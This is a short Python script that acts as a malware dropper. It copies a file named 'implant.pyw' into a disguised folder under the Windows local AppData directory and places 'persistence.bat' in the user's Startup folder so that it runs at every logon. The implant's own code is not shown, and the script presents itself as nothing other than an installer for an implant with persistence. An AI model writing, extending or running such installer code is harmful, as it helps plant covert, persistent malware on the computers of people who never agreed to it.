import shutil
import os
from pathlib import Path

## for local appdata
baselocal = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA")
if not baselocal:
    raise RuntimeError("error.")
## for appdata
baseappdata = os.environ.get("APPDATA") or os.environ.get("APPDATA")
if not baseappdata:
    raise RuntimeError("error.")

### FOR İMPLANT.py
# appdata

appdata_target = os.path.join(baselocal, "Python0loves0Fsnake")
os.makedirs(appdata_target, exist_ok=True)

# copy me
cwd = os.getcwd()

copyme = os.path.join(cwd, "implant.pyw")
shutil.copy2(copyme, appdata_target)
### For persistence.bat
startup_dir = Path(baseappdata) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
if not startup_dir.exists():
    raise FileNotFoundError(f"err: {startup_dir}")
copymeto = os.path.join(cwd ,"persistence.bat")
shutil.copy2(copymeto, startup_dir)
